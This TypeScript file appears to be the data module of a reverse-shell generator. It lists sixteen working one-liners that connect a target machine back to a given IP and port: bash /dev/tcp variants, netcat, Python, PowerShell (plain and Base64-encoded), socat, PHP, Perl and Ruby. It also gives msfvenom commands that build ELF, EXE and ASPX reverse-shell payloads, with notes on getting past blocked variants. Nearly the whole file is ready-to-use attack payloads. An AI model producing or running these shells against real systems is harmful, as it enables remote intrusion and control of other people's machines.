export type Shell = {
  id: string;
  name: string;
  /**
   * What the line is made for: a Unix shell, PowerShell, PowerShell through `-EncodedCommand`,
   * or your own machine.
   */
  runs: "shell" | "powershell" | "encoded" | "here";
  line: (ip: string, port: string) => string;
  note: string;
};

/** Put around the IP and the port to find them again in the finished line. */
export const MARK = "\u0001";

const powershellTcp = (ip: string, port: string) =>
  `$client = New-Object System.Net.Sockets.TCPClient('${ip}',${port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()`;

export const SHELLS: Shell[] = [
  {
    id: "bash-i",
    name: "Bash -i",
    runs: "shell",
    line: (ip, port) => `bash -i >& /dev/tcp/${ip}/${port} 0>&1`,
    note: "The classic one. It only works if bash was built with net redirections.",
  },
  {
    id: "bash-196",
    name: "Bash 196",
    runs: "shell",
    line: (ip, port) => `0<&196;exec 196<>/dev/tcp/${ip}/${port}; sh <&196 >&196 2>&196`,
    note: "The same idea over file descriptor 196, for when the classic one is blocked.",
  },
  {
    id: "bash-read",
    name: "Bash readline",
    runs: "shell",
    line: (ip, port) =>
      `exec 5<>/dev/tcp/${ip}/${port}; cat <&5 | while read line; do $line 2>&5 >&5; done`,
    note: "Runs each line you send in a loop. It does not need an interactive bash.",
  },
  {
    id: "nc-mkfifo",
    name: "Netcat mkfifo",
    runs: "shell",
    line: (ip, port) =>
      `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ${ip} ${port} >/tmp/f`,
    note: "Works with the common OpenBSD netcat, which has no -e option.",
  },
  {
    id: "nc-e",
    name: "Netcat -e",
    runs: "shell",
    line: (ip, port) => `nc -e /bin/sh ${ip} ${port}`,
    note: "Needs the traditional netcat, built with -e turned on.",
  },
  {
    id: "python3-socket",
    name: "Python 3 socket",
    runs: "shell",
    line: (ip, port) =>
      `python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${ip}",${port}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn("/bin/bash")'`,
    note: "Gives you a real terminal with bash.",
  },
  {
    id: "python3-short",
    name: "Python 3 short",
    runs: "shell",
    line: (ip, port) =>
      `python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("${ip}",${port}));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("sh")'`,
    note: "The same, in fewer characters.",
  },
  {
    id: "pwsh-tcp",
    name: "PowerShell TCP",
    runs: "powershell",
    line: powershellTcp,
    note: "Plain PowerShell with nothing to download.",
  },
  {
    id: "pwsh-base64",
    name: "PowerShell encoded",
    runs: "encoded",
    line: powershellTcp,
    note: "The same script in Base64, so quotes and special characters cannot break it.",
  },
  {
    id: "socat",
    name: "Socat TTY",
    runs: "shell",
    line: (ip, port) => `socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:${ip}:${port}`,
    note: "A full terminal with job control. Catch it with the socat listener below.",
  },
  {
    id: "php-exec",
    name: "PHP exec",
    runs: "shell",
    line: (ip, port) =>
      `php -r '$sock=fsockopen("${ip}",${port});exec("/bin/sh -i <&3 >&3 2>&3");'`,
    note: "Needs fsockopen and exec to be allowed in PHP.",
  },
  {
    id: "perl",
    name: "Perl socket",
    runs: "shell",
    line: (ip, port) =>
      `perl -e 'use Socket;$i="${ip}";$p=${port};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'`,
    note: "Works on most Unix systems that have Perl.",
  },
  {
    id: "ruby",
    name: "Ruby TCPSocket",
    runs: "shell",
    line: (ip, port) =>
      `ruby -rsocket -e'f=TCPSocket.open("${ip}",${port}).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'`,
    note: "One line of Ruby.",
  },
  {
    id: "msfvenom-elf",
    name: "Msfvenom ELF",
    runs: "here",
    line: (ip, port) =>
      `msfvenom -p linux/x64/shell_reverse_tcp LHOST=${ip} LPORT=${port} -f elf -o rev.elf`,
    note: "Run it on your own machine. It makes a 64-bit Linux program.",
  },
  {
    id: "msfvenom-exe",
    name: "Msfvenom EXE",
    runs: "here",
    line: (ip, port) =>
      `msfvenom -p windows/x64/shell_reverse_tcp LHOST=${ip} LPORT=${port} -f exe -o rev.exe`,
    note: "Run it on your own machine. It makes a 64-bit Windows program.",
  },
  {
    id: "msfvenom-aspx",
    name: "Msfvenom ASPX",
    runs: "here",
    line: (ip, port) =>
      `msfvenom -p windows/x64/shell_reverse_tcp LHOST=${ip} LPORT=${port} -f aspx -o shell.aspx`,
    note: "Run it on your own machine. It makes a web shell for Microsoft IIS.",
  },
];
